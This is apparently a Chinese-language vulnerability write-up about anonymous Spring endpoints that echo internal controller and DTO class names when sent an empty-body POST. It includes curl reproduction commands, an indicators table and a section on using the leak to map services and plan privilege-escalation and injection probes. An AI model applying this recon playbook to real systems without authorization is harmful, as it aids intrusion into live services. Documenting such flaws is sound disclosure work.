# 活动服务 `/acapi/.../public/*`：匿名缺 body 回显 Spring 控制器/DTO 全限定类名

## 一句话
`public` 分支的匿名接口只做了「业务鉴权豁免」，没做异常兜底。空 body 的 POST 触发
`HttpMessageNotReadableException` 的默认 message，把整条方法签名回显给未认证请求者：

```
Request body is missing: public com.<org>.<svc>.common.model.api.CommonResponse<?>
  com.<org>.<svc>.controller.ActivitySchedulePublicController.activitySchedulePoint(
    java.lang.String, com.<org>.<svc>.params.ActivitySchedulePointParam)
```

免费给出内部包名 / 控制器 / 方法 / DTO —— 服务结构测绘入口。

## 前置条件
- 匿名，无需任何凭据；CloudFront/CDN 前置也可直连。
- 只发空 body 或无效 ID 的请求（无副作用）。

## 复现

```bash
H=https://www.<domain>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 主判据：空 body 触发参数解析异常 → 回显方法签名
curl -sS --noproxy '*' -D- -A "$UA" -H 'Content-Type: application/json' \
  -X POST --data '' "$H/acapi/activity/public/v1/activity/schedules/point"
# HTTP/2 400
# {"rc":1,"mc":"Request body is missing: public com.<org>.<svc>.common.model.api.CommonResponse<?>
#   com.<org>.<svc>.controller.ActivitySchedulePublicController.activitySchedulePoint(
#   java.lang.String,com.<org>.<svc>.params.ActivitySchedulePointParam)","ma":[],"result":null}
# 响应头可见 x-cache: Error from cloudfront

# ② 证明 public 分支真的进了业务 Controller（不是兜底错误页）
curl -sS --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -X POST -d '{"id":1,"time":"00:00"}' "$H/acapi/activity/public/v1/activity/schedules/point"
# 200 {"rc":1,"mc":"ACTIVITY_SCHEDULE_NOT_EXIST","ma":[],"result":null}

# ③ 阴性对照：随机路径 → 普通 Spring 404（排除"所有响应都回显类名"）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$H/acapi/activity/public/v1/rand918273"
# 404 {"timestamp":"...","path":"/public/v1/rand918273","status":404,"error":"Not Found","requestId":"..."}

# ④ 鉴权对照：同族非 public 前缀 → 401
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$H/acapi/activity/v1/rand918273"
# 401
```

## 判据速查
| 观察 | 结论 |
|---|---|
| 空 body → 400 + `Request body is missing: ... com.<pkg>.controller.XxxController.method(...)` | 异常未兜底，泄露内部类名/方法签名 |
| 合法结构 body → 200 业务错误码（如 `XXX_NOT_EXIST`） | 该接口未走登录过滤器，public 分支有意豁免鉴权 |
| 随机路径 → Spring 默认 404 体 | 排除「所有响应都回显类名」的误判 |
| 同族非 public 路径 → 401 | 说明是「public 豁免 + 异常未处理」的组合 |

## 失败常见原因
- **400 但只有通用 "Bad Request"**：框架配了统一异常处理器，或没设 `Content-Type: application/json`。
- **415 Unsupported Media Type**：空 body 且缺 Content-Type；务必带 JSON 头。
- **404**：`public` 分支路径在目标版本不存在；先 GET/OPTIONS 探可用 public 前缀。
- **`x-cache: Error from cloudfront`**：属正常的 4xx 透传，不是假阴性。

## 横向价值
1. 拿到包名 → 推断同族服务名，配合首段路由枚举定位其它微服务。
2. 拿到控制器/方法名 → 反推同类 `public` 接口（"无 401 直接进业务"的写语义接口，同源 public 分支即见到 red-packets/take 一类）。
3. 拿到 DTO 类名 → 结合 Jackson 未知字段报错（`class com.x.Yyy (N known properties: ...)`）补全字段清单，用于后续越权/注入探测。